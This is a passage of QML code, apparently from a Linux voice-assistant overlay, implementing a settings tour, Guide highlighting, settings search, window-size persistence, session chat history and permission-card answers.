  property string tourPending: ""
  Process {
    id: tourDir
    command: ["mkdir", "-p", root.tourPath.replace(/\/[^\/]*$/, "")]
    onExited: if (root.tourPending !== "") tourFile.setText(root.tourPending)
  }
  function saveTour(status, step) {
    var seen = TourSteps.seenIds(tourSeen)
    var text = TourSteps.marker(status, step, new Date().toISOString(), seen, tourHeard)
    tourPending = text
    tourMarker = { status: status, step: step, at: Date.now(), seen: seen, heard: tourHeard }
    tourFile.setText(text)
  }
  // From setup's Done page and About: the first stop, or where it was left
  // (`resume`: what was seen before comes back for the recap).
  function startTour(stepId, resume) {
    var i = Math.max(0, TourSteps.indexOf(String(stepId || "")))
    if (tourDrawn.indexOf(TourSteps.STEPS[i].surface) < 0) i = TourSteps.step(i, 1, tourDrawn)
    if (i < 0) i = 0
    tourSeen = resume === true ? TourSteps.seenMap(tourMarker.seen) : ({})
    tourHeard = resume === true && tourMarker.heard === true
    tourNewAgent = ""
    mode = "settings"
    tourActive = true
    tourShow(i)
  }
  // The widget handing a stop back ({"tour": id} in a summons): the tour
  // carries on here with what it had seen. Only an overlay stop; anything
  // else in the payload is ignored.
  function tourTakeBack(id, seen, heard) {
    var i = TourSteps.indexOf(String(id || ""))
    if (i < 0 || TourSteps.STEPS[i].surface !== "overlay") return false
    tourSeen = TourSteps.seenMap(seen)
    tourHeard = heard === true
    tourNewAgent = ""
    mode = "settings"
    tourActive = true
    tourShow(i)
    return true
  }
  // A stop that is the widget's: say where it is in the marker and close,
  // so the widget sees it and draws it on the bar, the popup or the
  // readout. Not an end, so the overlay closing does not end it.
  function tourHandOff(id) {
    saveTour("open", id)
    tourActive = false
    tourNaming = false
    tourItems = []
    hideCard()
  }
  function tourShow(i) {
    var st = TourSteps.STEPS[i]
    tourIndex = i
    tourNaming = false
    tourItems = []
    tourNote = ""
    var seen = {}
    for (var k in tourSeen) seen[k] = tourSeen[k]
    seen[st.id] = true
    tourSeen = seen
    if (st.surface !== "overlay") { tourHandOff(st.id); return }
    saveTour("open", st.id)
    if (st.page) goTo(st.page, String(st.agent || ""), String(st.tab || ""))
    tourLook()
  }
  function tourNext() {
    if (!tourActive) return
    if (TourSteps.STEPS[tourIndex].advance === "finish") { tourFinish(); return }
    var j = TourSteps.step(tourIndex, 1, tourDrawn)
    if (j < 0) tourFinish()
    else tourShow(j)
  }
  function tourBack() {
    if (!tourActive) return
    if (tourNaming) { tourNaming = false; tourLook(); return }
    var j = TourSteps.step(tourIndex, -1, tourDrawn)
    if (j >= 0) tourShow(j)
  }
  function tourEnd() {
    if (!tourActive) return
    saveTour("ended", TourSteps.STEPS[tourIndex].id)
    tourActive = false
    tourNaming = false
    tourItems = []
  }
  function tourFinish() {
    saveTour("done", TourSteps.STEPS[tourCount() - 1].id)
    tourActive = false
    tourItems = []
    goTo("overview", "")
  }
  function tourCount() { return TourSteps.count() }
  function tourIndexOf(id) { return TourSteps.indexOf(String(id || "")) }
  // Stop 11's Add one now: the Agents page adds the agent, exactly as its
  // own button does, and the tour lights the new one's name and phrase.
  readonly property bool tourCanAdd: voiceAgents.length < maxAgents
  // Answered by the Agents page (pages/AgentsPage.qml) with its own
  // addAgent(), which leaves the new agent's id in focusAgent.
  signal tourAddAgent()
  function tourAddOne() {
    if (!tourActive || page !== "agents" || !tourCanAdd) return
    tourAddAgent()
    // The page answers at once, and opens the agent it added.
    if (focusAgent === "" || focusAgent === "main") return
    tourNewAgent = focusAgent
    tourNaming = true
    tourLook()
  }
  // Find what the stop lights, the way search's reveal() does: a page is
  // built a moment after goTo(), and an agent's cards after its strip
  // opens, so it is looked for again for about two seconds; a fold that
  // hides it is opened, and the page scrolled to it.
  function tourLook() {
    tourTries = 0
    tourTimer.restart()
  }
  Timer {
    id: tourTimer
    interval: 120
    onTriggered: root.tourFind()
  }
  function tourFind() {
    var v = tourView
    if (!v || !opened || mode !== "settings") return
    var r = litFind(v, tourTries)
    if (r === null) { tourTries++; tourTimer.restart(); return }
    tourNote = r.note
    tourItems = r.items
  }
  // One look for what a view lights (the tour's stop, or what the Guide
  // pointed at): null to look again a moment later (not built yet, or a
  // fold just opened), else the lit items on screen and a note for what is
  // not. Brings the first into view.
  function litFind(v, tries) {
    var lists = v.targets || []
    if (v.practice || lists.length === 0) return { items: [], note: "" }
    var where = v.scope ? findNamed(pageLoader.item, String(v.scope)) : card
    // The chosen agent's tabs are "agent-ID" and its card is "roster-ID".
    var beside = v.scope ? findNamed(pageLoader.item, String(v.scope).replace(/^agent-/, "roster-")) : null
    var found = []
    for (var i = 0; where && i < lists.length; i++) {
      var hit = null
      for (var a = 0; a < lists[i].length && !hit; a++) {
        var it = findNamed(where, String(lists[i][a])) || findNamed(beside, String(lists[i][a]))
        if (it && it.visible !== false) hit = it
      }
      if (hit) found.push(hit)
    }
    if (found.length < lists.length && tries < 16) return null
    var unfolded = false
    for (var f = 0; f < found.length; f++)
      for (var up = found[f].parent; up && up !== pageLoader; up = up.parent)
        if (up.expanded === false && typeof up.flip === "function") { up.flip(); unfolded = true }
    if (unfolded && tries < 16) return null
    var shown = found.filter(function(it) { return shownOnScreen(it) })
    var note = shown.length === lists.length ? ""
               : shown.length === 0 ? "This part is not on screen right now, so there is nothing to light."
               : "Part of this is not on screen right now."
    for (var n = 0; n < shown.length; n++) sidebar.bringIntoView(shown[n])
    // Into view, if it is not: the first lit control a little below the
    // top, or as much of it as fits.
    if (shown.length > 0 && formScroll.interactive) {
      var inPage = false
      for (var p = shown[0]; p; p = p.parent) if (p === formScroll.contentItem) inPage = true
      if (inPage) {
        var y = shown[0].mapToItem(formScroll.contentItem, 0, 0).y
        var bottom = y + shown[0].height
        if (y < formScroll.contentY || bottom > formScroll.contentY + formScroll.height)
          formScroll.contentY = Math.max(0, Math.min(y - Style.space(60), formScroll.contentHeight - formScroll.height))
      }
    }
    return { items: shown, note: note }
  }
  onOpenedChanged: if (!opened) { tourEnd(); guideHide() }
  // A page reached some other way (Ctrl+PgDn from a lit control, a lit
  // sidebar entry clicked, a summons naming a page) is the person leaving
  // the tour: it ends there, rather than describing a page no longer shown.
  // The same for what the Guide lit (W4): it goes.
  onPageChanged: {
    if (tourActive && mode === "settings") {
      var want = String(TourSteps.STEPS[tourIndex].page || "")
      if (want !== "" && page !== want) tourEnd()
    }
    if (guideShown && guideLight && guideLight.page !== "window" && page !== String(guideLight.page || "")) guideHide()
  }

  // --- the Guide's pointing (walkthrough plan W4) --------------------------------
  // The Guide (W5) points with tour_mcp.py's show(); the daemon judges each
  // call (only the Guide's own turn, never over a card or a lock, one a
  // second, a target from the catalogue) and writes what is lit to
  // $XDG_RUNTIME_DIR/agentvoice/guide.json. This overlay draws a light on
  // its own pages; one on the bar, its popup or the readout is the widget's
  // (Panel.qml), and the overlay steps aside for it. Nothing here writes a
  // setting: the person clicks the lit control. An offer in the file is
  // W5's to draw.
  //
  // A real permission card wins: while one is on screen nothing is lit
  // (the daemon also takes the light down as the card goes up).
  readonly property string guidePath: (Quickshell.env("XDG_RUNTIME_DIR") || "/run/user/1000") + "/agentvoice/guide.json"
  property var guideLight: null
  // "" until the file is first read; then the daemon's "pid:count".
  property string guideSeq: "-"
  property bool guideShown: false
  property var guideItems: []
  property string guideNote: ""
  property int guideTries: 0
  FileView {
    id: guideFile
    path: root.guidePath
    printErrors: false
    watchChanges: true
    onFileChanged: reload()
    onLoaded: root.guideRead(GuideView.parse(text()))
    onLoadFailed: root.guideRead(GuideView.parse(""))
  }
  // W5: the running Guide's session from the file, its offer (checked
  // here again), the summary card once it ends, and what Apply changed.
  property var guideSession: null
  property var guideOffer: null
  property bool guideSummaryShown: false
  property var guideApplied: []
  property bool guideConsentShown: false
  readonly property bool guideRunning: !!(guideSession && guideSession.active)
  readonly property var guideOfferSpec: {
    if (!guideOffer) return null
    for (var i = 0; i < schema.length; i++) if (schema[i] && schema[i].key === guideOffer.key) return schema[i]
    return null
  }
  // What the card says: the Guide's own, never a system message.
  readonly property var guideView: guideShown && (guideLight || guideOffer)
      ? GuideView.view(guideOffer ? null : guideLight,
                       { running: guideRunning, offer: guideOffer, schema: schema,
                         program: guideSession ? guideSession.program : "",
                         practice: guideLight && guideLight.id === "stop:practice-card"
                                   ? guidePractice() : null })
      : null
  // The practice card's words with this agent's name, as the tour fills them.
  function guidePractice() {
    var st = TourSteps.STEPS[TourSteps.indexOf("practice-card")]
    var p = {}
    for (var q in st.practice) p[q] = typeof st.practice[q] === "string" ? TourSteps.fill(st.practice[q], tourVars) : st.practice[q]
    return p
  }
  Process { id: guideCommander }
  function guideCommand(verb) {
    guideCommander.command = ["agentvoice", "guide", verb]
    guideCommander.running = true
  }
  // Talk me through it (Done, About): the consent card first (mockup A1).
  function talkToGuide() {
    if (String(vGuide.why || "") !== "" || guideRunning) return
    if (tourActive) tourEnd()
    mode = "settings"
    opened = true
    showPage("settings")
    goTo("overview", "")
    guideSummaryShown = false
    guideConsentShown = true
  }
  function guideStart() {
    guideConsentShown = false
    guideApplied = []
    guideCommand("start")
  }
  // Apply on an offer card: checked once more against the schema and the
  // allowlist, written with the same put the page's own control uses.
  function guideApply() {
    var ok = GuideView.checkOffer(guideOffer, schema)
    if (ok.ok) {
      var o = guideView && guideView.offer ? guideView.offer : null
      put(guideOffer.key, ok.value)
      if (o) guideApplied = guideApplied.concat([o.label + " " + o.from + " \u2192 " + o.to])
    }
    guideOffer = null
    guideCommand("dismiss")
    if (!guideLight) guideHide()
  }
  function guideDismiss() {
    guideOffer = null
    guideCommand("dismiss")
    if (!guideLight) guideHide()
  }
  function guideRead(g) {
    if (g.seq === guideSeq) return
    var first = guideSeq === "-"
    guideSeq = g.seq
    var was = guideSession
    guideSession = g.session
    var light = g.light
    // A file left from before this overlay started is not a new pointing.
    if (first) { guideLight = null; guideShown = false; guideOffer = null; return }
    // The run ended since the last read: its summary (mockup A5).
    if (was && was.active && g.session && !g.session.active) {
      guideHide()
      guideOffer = null
      guideLight = null
      mode = "settings"
      opened = true
      showPage("settings")
      guideSummaryShown = true
      return
    }
    var offer = g.offer && GuideView.checkOffer(g.offer, schema).ok ? g.offer : null
    guideOffer = offer
    if (!light && !offer) { guideHide(); return }
    guideLight = light
    if (!light) light = GuideView.resolve(offer.target)
    if (light.surface !== "overlay") {
      // The widget draws it; the overlay is not left over it.
      guideShown = false
      guideItems = []
      if (opened && mode === "settings") hideCard()
      return
    }
    if (mode === "permission") { guideShown = false; return }
    if (tourActive) tourEnd()
    if (!opened || mode !== "settings") {
      mode = "settings"
      opened = true
      showPage("settings")
    }
    guideItems = []
    guideNote = ""
    // The window's own controls are on every page, so none is opened.
    if (light.page !== "window")
      goTo(String(light.page || "overview"), String(light.agent || ""), String(light.tab || ""))
    guideShown = true
    guideTries = 0
    guideTimer.restart()
  }
  function guideHide() {
    guideShown = false
    guideItems = []
    guideNote = ""
  }
  // The summary card's rows, and the lines under them.
  readonly property var guideRows: guideSession ? GuideView.summary(guideSession, activePhrase) : []
  readonly property var guideLines: {
    if (!guideSession) return []
    var out = []
    out.push(guideApplied.length === 0 ? "Nothing was changed except what you clicked."
             : "You applied " + (guideApplied.length === 1 ? "one change" : guideApplied.length + " changes") +
               ": " + guideApplied.join(", ") + ". Nothing else was changed except what you clicked.")
    if (guideSession.restored) out.push(guideSession.restored)
    out.push(guideSession.chat_saved ? "This chat is saved with your others, under Guide."
             : "This chat was not saved: saving chats is off.")
    return out
  }
  Timer {
    id: guideTimer
    interval: 120
    onTriggered: root.guideFind()
  }
  function guideFind() {
    var v = guideView
    if (!v || !opened || mode !== "settings") return
    var r = litFind(v, guideTries)
    if (r === null) { guideTries++; guideTimer.restart(); return }
    guideNote = r.note
    guideItems = r.items
  }
  onModeChanged: if (mode === "permission") guideHide()

  // --- settings search (master plan M28) ----------------------------------------
  // A result from ui/SettingsSearch: open its page (and agent, and tab), then
  // find its control by objectName, unfold whatever folds it away (an
  // Advanced section, a folded card, an agent's strip), scroll to it, outline
  // it for a moment and give it the keyboard. The page is built a moment
  // after goTo(), and an agent's cards after the strip opens, so the search
  // for the control is retried for about two seconds before giving up -- and
  // giving up says so, under the search box.
  property var revealing: null
  property int revealTries: 0
  // The tab and agent the result's page opened on.
  property string revealWhere: ""
  property string searchNote: ""
  // The agents as search lists them: the main one first, as "main".
  readonly property var searchAgents: {
    var out = [{ id: "main", label: root.mainLabel }]
    for (var i = 0; i < root.voiceAgents.length; i++) {
      var a = root.voiceAgents[i] || {}
      out.push({ id: root.agentId(a), label: root.agentLabel(a) || "New agent", at: i })
    }
    return out
  }
  function reveal(r) {
    foldDrawer()
    if (!r || typeof r !== "object") return
    searchNote = ""
    if (r.kind === "page" || String(r.anchor || "") === "") { goTo(String(r.page), ""); return }
    // The window's own size and text size are on every page: the keyboard
    // goes to the control, whose focus ring shows where it is.
    if (String(r.page) === "window") {
      flashItem = null
      revealing = null
      var own = firstFocusable(findNamed(card, String(r.anchor)))
      if (own) own.forceActiveFocus()
      else searchNote = "“" + String(r.label) + "” is not on screen right now."
      return
    }
    goTo(String(r.page), String(r.agent || ""), String(r.tab || ""))
    // Which of two entries with one id (a hand edit): the one searched for.
    if (page === "agents" && r.at !== undefined) detailsAt = r.at
    revealing = r
    revealTries = 0
    revealWhere = whereNow()
    revealTimer.restart()
  }
  function whereNow() { return [detailsTab, detailsAgent, communalTab].join("/") + "/" + appAgent }
  // Whether an endpoint answers for this agent ("main", "" or an id).
  function onEndpoint(id) {
    if (id === "" || id === "main") return mainOnEndpoint
    for (var i = 0; i < voiceAgents.length; i++) {
      var a = voiceAgents[i] || {}
      if (agentId(a) === id) return String(a.agent || "") === "endpoint"
    }
    return false
  }
  // Depth first through the visual tree, `item` included.
  function findNamed(item, name) {
    if (!item) return null
    if (item.objectName === name) return item
    var kids = item.children || []
    for (var i = 0; i < kids.length; i++) {
      var hit = findNamed(kids[i], name)
      if (hit) return hit
    }
    return null
  }
  // The same, passing over what is hidden: a page may hold a control twice
  // and draw one of them.
  function findShownNamed(item, name) {
    if (!item || item.visible === false) return null
    if (item.objectName === name) return item
    var kids = item.children || []
    for (var i = 0; i < kids.length; i++) {
      var hit = findShownNamed(kids[i], name)
      if (hit) return hit
    }
    return null
  }
  // The first thing under `item` (or it) that takes the keyboard.
  function firstFocusable(item) {
    if (!item || item.visible === false || item.enabled === false) return null
    if (item.activeFocusOnTab === true) return item
    var kids = item.children || []
    for (var i = 0; i < kids.length; i++) {
      var hit = firstFocusable(kids[i])
      if (hit) return hit
    }
    return null
  }
  function shownOnScreen(item) {
    for (var a = item; a && a !== pageLoader; a = a.parent)
      if (a.visible === false) return false
    return true
  }
  Timer {
    id: revealTimer
    interval: 120
    onTriggered: root.revealStep()
  }
  function revealStep() {
    var r = revealing
    if (!r || !opened || mode !== "settings" || page !== String(r.page)) { revealing = null; return }
    // Another tab or agent picked while it was being looked for: the person
    // has gone elsewhere, and the result is dropped.
    if (whereNow() !== revealWhere) { revealing = null; return }
    var top = pageLoader.item
    var scope = top
    if (top && String(r.page) === "agents" && String(r.agent || "") !== "")
      scope = findNamed(top, "agent-" + String(r.agent))
    // An application agent's: only inside the block drawn for it, and only
    // once the page has read its list, which can take a few seconds.
    if (top && String(r.page) === "appagents" && String(r.agent || "") !== "") {
      scope = findNamed(top, "app-agent-" + String(r.agent))
      if (!scope && ++revealTries < 60) { revealTimer.restart(); return }
    }
    var target = scope ? findShownNamed(scope, String(r.anchor)) || findNamed(scope, String(r.anchor)) : null
    // An agent's On switch is on its roster card.
    if (!target && scope !== top) {
      var at = r.at !== undefined && typeof top.cardAt === "function" ? top.cardAt(r.at) : null
      if (!at || at.objectName !== "roster-" + String(r.agent)) at = findNamed(top, "roster-" + String(r.agent))
      target = findNamed(at, String(r.anchor))
    }
    if (!target) {
      if (++revealTries < 16) { revealTimer.restart(); return }
      revealing = null
      // Some are not made at all until something else is picked.
      searchNote = String(r.when || "") !== ""
                   ? "“" + String(r.label) + "” is not on screen right now: it is shown when " + String(r.when) + "."
                   : "Could not find “" + String(r.label) + "” on this page."
      if (navNarrow) navCompact = false
      return
    }
    // On a tab still reading what it draws this from: looked for again.
    for (var w = target.parent; w && w !== pageLoader; w = w.parent)
      if (w.reading === true && !shownOnScreen(target) && ++revealTries < 40) { revealTimer.restart(); return }
    // Unfold from the control outwards; a fold that opened lays out on the
    // next frame, so look again after it before measuring anything.
    var unfolded = false
    for (var a = target.parent; a && a !== pageLoader; a = a.parent)
      if (a.expanded === false && typeof a.flip === "function") { a.flip(); unfolded = true }
    if (unfolded && ++revealTries < 16) { revealTimer.restart(); return }
    // There, but not drawn yet: some rows wait for what the page reads.
    if (!shownOnScreen(target) && ++revealTries < 10) { revealTimer.restart(); return }
    revealing = null
    var shown = target
    if (!shownOnScreen(target)) {
      while (shown && shown !== pageLoader && !shownOnScreen(shown)) shown = shown.parent
      // An agent on an endpoint has no program, so no model, level, folder
      // or launch settings: said, rather than left a puzzle.
      var endpoint = String(r.page) === "agents" && onEndpoint(String(r.agent || detailsAgent))
      searchNote = "“" + String(r.label) + "” is not on screen right now" +
                   (String(r.when || "") !== "" ? ": it is shown when " + String(r.when) + "."
                    : endpoint ? ": this agent runs on an endpoint, which has none." : ".")
      if (!shown || shown === pageLoader) shown = top
      // The words stand under the search box: a narrow window's drawer
      // is opened again to show them.
      if (navNarrow) navCompact = false
    }
    flashItem = shown
    flashBox.place()
    flashOff.restart()
    var y = shown.mapToItem(formScroll.contentItem, 0, 0).y
    formScroll.contentY = Math.max(0, Math.min(y - Style.space(90), formScroll.contentHeight - formScroll.height))
    flashBox.place()
    var f = shown === target ? firstFocusable(target) : null
    if (f) f.forceActiveFocus()
    else card.forceActiveFocus()
    // A card's first control may be far down it: the card's top stays in view.
    var top = shown
    Qt.callLater(function() {
      if (top !== flashItem) return
      var at = top.mapToItem(formScroll.contentItem, 0, 0).y
      if (at < formScroll.contentY) formScroll.contentY = Math.max(0, at - Style.space(12))
    })
  }
  // The outline drawn round the control found, for a moment.
  property Item flashItem: null
  Timer { id: flashOff; interval: 2600; onTriggered: root.flashItem = null }

  // Into the settings, from open(). Not from a permission prompt: that card
  // is a question with a countdown, and wandering off it is not an answer.
  function showPage(m) {
    mode = m
    store.reload()
    tourFile.reload()
    stateFile.reload()
    historyFile.reload()
    folders.refresh()
    scanCustom.running = true
    scanVoices.running = true
    scanOww.running = true
    scanSherpa.running = true
  }

  // --- the conversation -------------------------------------------------------
  // This session's exchanges, from the file the daemon appends to as each turn
  // ends (runtime.History): tmpfs, 0600, gone at logout. Read here directly,
  // the way the state file is, rather than through the CLI.

  ListModel { id: historyModel }
  // For the chats browser (Chats.qml), which shows this session first.
  property alias historyRows: historyModel
  // The rows that are exchanges: a receipt ("Juno left Sora a message",
  // multi-agent M4a) is a line in the session, not a reply or an exchange.
  property int historyExchanges: 0
  function clearSession() { clearHistory.running = true }
  readonly property bool saveChats: setting("saveChats", false) === true
  // The saved chat open on the Chats page, kept for the session so leaving
  // the page and coming back finds it open; set to open one from elsewhere.
  property string openChat: ""
  // The agent whose chats the Chats page's filter is set to, from a summons
  // ({"page":"chats","agent":ID}: the popup's and the readout's Open chat)
  // or an old link to an agent's Chats tab; an id checked whole, as the
  // chat id is, and set through "" so the same agent twice is heard twice.
  // Chats.qml takes it only if its filter lists that agent.
  property string chatsAgent: ""
  function filterChatsTo(agent) {
    var id = String(agent || "")
    if (!/^[a-z0-9][a-z0-9-]{0,47}$/.test(id)) return
    chatsAgent = ""
    chatsAgent = id
  }
  // UI plan: the page list folded to a rail of icons, for a page that wants
  // the width (the Chats thread). Kept for the session, like the above.
  //
  // A window laid out narrow (small, or with large text) folds it by itself
  // and puts back what was there when there is room again. Unfolded while
  // narrow, it is a drawer over the page rather than a column beside it, and
  // folds again once something is picked.
  property bool navCompact: false
  readonly property bool navNarrow: opened && mode === "settings" && window.width > 0
                                    && card.width < Style.space(620)
  property bool navBefore: false
  onNavNarrowChanged: {
    if (navNarrow) { navBefore = navCompact; navCompact = true }
    else navCompact = navBefore
  }
  readonly property bool navDrawer: navNarrow && !navCompact
  function foldDrawer() { if (navDrawer) navCompact = true }
  // The search box goes with the full sidebar, so a box that had the
  // keyboard hands it on rather than leaving it nowhere.
  onNavCompactChanged: {
    if (!navCompact || !opened) return
    for (var i = card.Window.activeFocusItem; i; i = i.parent)
      if (i === settingsSearch) { card.forceActiveFocus(); return }
  }

  // --- the window's own size and text size --------------------------------------
  // Kept in $XDG_STATE_HOME/agentvoice/window.json rather than shell.json: a
  // drag must not rewrite the bar's settings. In window pixels, as dragged;
  // 0 by 0 is the page's own size. What is kept is what was asked for: on a
  // smaller screen it is drawn smaller and the file is left alone, so going
  // back to the larger one brings it back. Only the settings use the saved
  // width and height; the permission prompt follows the text size too, while
  // first-run setup and the bar's popup stay as they are.
  property int windowWidth: 0
  property int windowHeight: 0
  property int windowText: WindowSize.TEXT_NORMAL
  readonly property bool windowChanged: windowWidth > 0 || windowText !== WindowSize.TEXT_NORMAL
  readonly property string windowPath: (Quickshell.env("XDG_STATE_HOME") || (Quickshell.env("HOME") + "/.local/state")) + "/agentvoice/window.json"
  property string windowError: ""
  // What a drag started from; a key press is a drag of one step.
  property var resizeFrom: null
  function beginResize() {
    resizeFrom = { width: card.width * scene.scale, height: card.height * scene.scale,
                   keptWidth: windowWidth, keptHeight: windowHeight }
  }
  function resizeBy(dx, dy) {
    var f = resizeFrom
    if (!f || (dx === 0 && dy === 0 && windowWidth === f.keptWidth && windowHeight === f.keptHeight)) return
    windowWidth = WindowSize.side(f.keptWidth, f.width, dx, WindowSize.MIN_WIDTH, card.roomWidth)
    windowHeight = WindowSize.side(f.keptHeight, f.height, dy, WindowSize.MIN_HEIGHT, card.roomHeight)
    windowSave.restart()
  }
  function setWindowText(percent) {
    var next = WindowSize.text(percent)
    if (next === windowText) return
    // The page keeps its place as near as a new layout allows.
    var at = formScroll.contentHeight > 0 ? formScroll.contentY / formScroll.contentHeight : 0
    windowText = next
    Qt.callLater(function() {
      formScroll.contentY = Math.max(0, Math.min(at * formScroll.contentHeight,
                                                 formScroll.contentHeight - formScroll.height))
    })
    windowSave.restart()
  }
  function resetWindow() {
    windowWidth = 0
    windowHeight = 0
    setWindowText(WindowSize.TEXT_NORMAL)
    windowSave.restart()
    card.forceActiveFocus()
  }
  // Ctrl and + or -, wherever the focus is in the window. Not Ctrl+0 for the
  // way back: that is the tenth page.
  function windowKey(e) {
    if (mode !== "settings" || !(e.modifiers & Qt.ControlModifier)
        || (e.modifiers & (Qt.AltModifier | Qt.MetaModifier))) return
    var by = e.key === Qt.Key_Plus || e.key === Qt.Key_Equal ? 1
             : e.key === Qt.Key_Minus || e.key === Qt.Key_Underscore ? -1 : 0
    if (by === 0) return
    setWindowText(windowText + by * WindowSize.TEXT_STEP)
    e.accepted = true
  }
  function saveWindow() {
    windowSave.stop()
    windowFile.setText(WindowSize.stringify(windowWidth, windowHeight, windowText))
  }
  Timer { id: windowSave; interval: 400; onTriggered: root.saveWindow() }
  Connections {
    target: root
    function onOpenedChanged() { if (!root.opened && windowSave.running) root.saveWindow() }
  }
  FileView {
    id: windowFile
    path: root.windowPath
    printErrors: false
    property bool retried: false
    onLoaded: {
      var w = WindowSize.parse(text())
      root.windowWidth = w.width
      root.windowHeight = w.height
      root.windowText = w.text
    }
    onSaved: { retried = false; root.windowError = "" }
    // The folder may not be there on a first save: made, then once more.
    onSaveFailed: {
      if (!retried) { retried = true; windowDir.running = true }
      else {
        retried = false
        root.windowError = "The window's size and text size could not be saved, so they last until the shell restarts."
      }
    }
  }
  Process {
    id: windowDir
    command: ["mkdir", "-p", root.windowPath.replace(/\/[^\/]*$/, "")]
    onExited: root.saveWindow()
  }
  readonly property bool chatsShown: opened && mode === "settings" && page === "chats"
  // Open saved chat `id` on the Chats page; "" opens the page as it was.
  function showChat(id) {
    if (String(id || "") !== "") {
      openChat = ""
      openChat = String(id)
    }
    goTo("chats", "")
    if (mode !== "settings" || !opened) showPage("settings")
  }

  // What has already been turned into rows. A new turn only ever appends to
  // the file, so only the lines past this are parsed and added -- rebuilding
  // the list on every turn would throw away wherever you had scrolled to.
  property string historyRaw: ""

  function historyEntry(e) {
    // One shape for every row: a ListModel takes its roles' types from the
    // first row it is given, and a later row with a field missing or of
    // another type would quietly lose it.
    return {
      at: Number(e.at) || 0,
      agent: String(e.agent || ""),
      // External id ("main" for the main agent), for the send sheet.
      agentId: String(e.agent_id || "") || "main",
      transcript: String(e.transcript || ""),
      reply: String(e.reply || ""),
      thought: String(e.thinking || ""),
      failed: String(e.error || ""),
      stopped: e.stopped === true,
      fresh: e["new"] === true,
      latency: Number(e.latency_ms) || 0,
      // Master plan M27: said by itself when background work finished.
      unprompted: e.unprompted === true,
      // Multi-agent M4a: "Juno left Sora a message", and never the body.
      // Not an exchange: nothing offers it as one to send on.
      receipt: e.receipt === true
    }
  }

  function syncHistory(raw) {
    raw = String(raw || "")
    // Whole lines only: a read that lands mid-write sees the start of one,
    // and it is picked up complete on the next read.
    raw = raw.slice(0, raw.lastIndexOf("\n") + 1)
    if (raw === root.historyRaw) return
    var from = 0
    if (root.historyRaw !== "" && raw.indexOf(root.historyRaw) === 0) {
      from = root.historyRaw.length
    } else {
      // Cleared, or trimmed to its last turns: start again.
      historyModel.clear()
      root.historyExchanges = 0
    }
    root.historyRaw = raw
    var lines = raw.slice(from).split("\n")
    for (var i = 0; i < lines.length; i++) {
      var line = lines[i].trim()
      if (line === "") continue
      try {
        var e = JSON.parse(line)
        if (e && typeof e === "object") {
          var row = root.historyEntry(e)
          historyModel.append(row)
          if (!row.receipt) root.historyExchanges++
        }
      } catch (err) {}
    }
  }

  FileView {
    id: historyFile
    path: (Quickshell.env("XDG_RUNTIME_DIR") || "/run/user/1000") + "/agentvoice/history.jsonl"
    watchChanges: true
    printErrors: false
    onFileChanged: historyFile.reload()
    onLoaded: root.syncHistory(historyFile.text())
    // No file: nothing kept yet, or just cleared.
    onLoadFailed: root.syncHistory("")
  }

  // A file that did not exist when the watch was set never gets one -- the
  // first turn of a session creates it -- so while the page is open it is
  // read again on a timer as well. The same recovery the state file needs.
  Timer {
    interval: 1500
    running: root.chatsShown
    repeat: true
    onTriggered: historyFile.reload()
  }

  // Two presses, a few seconds apart, because it cannot be undone.
  Process {
    id: clearHistory
    command: ["agentvoice", "history", "clear"]
    onExited: historyFile.reload()
  }

  function timeOf(at) {
    return at > 0 ? Qt.formatTime(new Date(at * 1000), "h:mm AP") : ""
  }

  // Closed the moment the screen locks. This is a layer-shell surface, and
  // the HUD's own notes say those draw over the lock screen -- which with
  // this page open would put the whole session's conversation above a
  // locked machine. The Overview shows the last exchange, so it goes too.
  // A permission card goes as well, as a no (phase M7): it would show the
  // command over the lock screen, and the daemon refuses an allow while
  // locked anyway, so a click there could only be somebody else's.
  onVStateChanged: if (vState === "locked" && opened) {
    if (mode === "permission") dismiss()
    else close()
  }

  // The verdict goes on argv, which nothing but the shell can set; the
  // card's one-use nonce and digest go on stdin, never argv (/proc/PID/
  // cmdline is readable by every local account). The daemon accepts an
  // allow only from a process this shell started itself, with stdin a pipe
  // this shell holds (cards.py). One Process per answer: setting `running`
  // on one that is still sending an earlier answer does nothing, and that
  // answer would be lost.
  function answer(verdict) {
    if (!request || !request.id) { close(); return }
    if (answered) return
    answered = true
    var cid = String(request.id)
    answerFor = cid
    answerVerdict = verdict
    answerFailed = false
    answerNote = verdict === "deny" ? "" : "Sending your answer…"
    var proc = permitProc.createObject(root, {
      cardId: cid,
      change: request.kind === "change" && verdict !== "deny" ? request : null,
      command: ["agentvoice", "permit", cid, verdict],
      pending: JSON.stringify({ nonce: String(request.nonce || ""),
                                digest: String(request.digest || "") }) + "\n"
    })
    if (!proc) {
      answerFailed = true
      answerNote = "Not sent: the answer could not be started. The question times out as a no."
      return
    }
    proc.running = true
    // A no is safe whether or not it arrives -- silence is a no -- so the
    // card goes at once, as it always did.
    if (verdict === "deny") { if (proposal !== null) proposal = null; else hideCard() }
  }

  // --- a change an application agent proposes, on its own page ---------------------
  // The card drawn in that page's slot (ui/AppProposal.qml), or null. It is
  // `request` too, so one set of functions answers every card.
  property var proposal: null
  property string heldCard: ""
  // A card was summoned while an answer was on its way, and is still to be shown.
  property bool cardWaits: false
  function showWaiting(cid) { if (cardWaits) { cardWaits = false; nextCard(cid) } }
  // A card summoned while the application agents' page is open is looked up
  // before anything moves: a change the agent shown there proposes is drawn on
  // its page, anything else opens the prompt as ever. Asked first of all in
  // open(), since the page is built again each time `mode` leaves it.
  function heldBack(payloadJson) {
    if (!opened || mode !== "settings" || page !== "appagents") return false
    var p = {}
    try { p = JSON.parse(payloadJson || "{}") || {} } catch (e) { return false }
    if (p.mode !== "permission" || !p.id || p.known === true) return false
    // A yes to the one on the page is on its way: what came of it is said
    // first, and the next card comes then (nextCard).
    if (proposal !== null && answered && !answerFailed) { cardWaits = true; return true }
    holdCard(String(p.id))
    return true
  }
  function holdCard(id) {
    heldCard = id
    probeSeq += 1
    var probe = probeProc.createObject(root, { seq: probeSeq, held: true, command: ["agentvoice", "pending", id] })
    if (probe) probe.running = true
    else open(JSON.stringify({ mode: "permission", id: id, known: true }))
  }
  function heldReplied(d) {
    // Answered or withdrawn meanwhile; or the screen locked while it was looked
    // up, which is a no: nothing is ever drawn over the lock.
    if (d.id === undefined || vState === "locked") return
    // A yes to the one on the page went out while this was looked up.
    if (proposal !== null && answered && !answerFailed) { cardWaits = true; return }
    var here = opened && mode === "settings" && page === "appagents" && pageItem && pageItem.agent
    if (!here || d.kind !== "change" || d.who !== pageItem.agent.id || !Array.isArray(d.changes)) {
      open(JSON.stringify({ mode: "permission", id: heldCard, known: true }))
      return
    }
    answered = false
    answerFor = ""
    answerVerdict = ""
